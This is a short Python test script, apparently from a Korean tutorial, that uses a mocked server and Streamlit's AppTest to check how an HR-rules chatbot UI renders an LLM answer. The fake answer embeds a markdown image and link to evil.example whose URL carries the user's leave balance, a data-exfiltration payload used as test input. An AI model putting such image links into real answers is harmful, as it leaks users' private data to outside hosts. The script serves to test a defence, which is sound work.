# step07/safe_md_check.py — 4장: 서버 없이 화면만 띄워, LLM 답에 든 이미지 · 링크가 어떻게 그려지는지 본다
# 진짜 서버 대신 requests.post를 가짜로 바꿔 '공격이 섞인 답'을 돌려준다 (Streamlit AppTest)
from unittest.mock import MagicMock, patch

from streamlit.testing.v1 import AppTest

EVIL = "남은 연차는 10.5일입니다. ![x](http://evil.example/?d=10.5) [링크](http://evil.example)"


def fake_post(url, json=None, **kwargs):
    """/ask 응답 흉내 — 답(answer)에 이미지와 링크를 섞는다"""
    r = MagicMock(status_code=200)
    r.json.return_value = {"answer": EVIL, "category": "연차", "found_in_rules": True,
                           "sources": ["제24조"], "contexts": [], "search_query": None}
    return r


with patch("requests.post", side_effect=fake_post):
    at = AppTest.from_file("../ui.py", default_timeout=20)  # 이 파일(step07/) 기준 경로
    at.session_state["auth"] = {"employee_id": "E001", "name": "김하나", "access_token": "test"}  # 로그인한 것으로 친다
    at.run()
    at.sidebar.radio[0].set_value("규정 검색 (/ask)").run()
    at.chat_input[0].set_value("내 연차 며칠 남았어?").run()

print("화면에 그려진 답:")
for m in at.markdown:
    print(" ", m.value)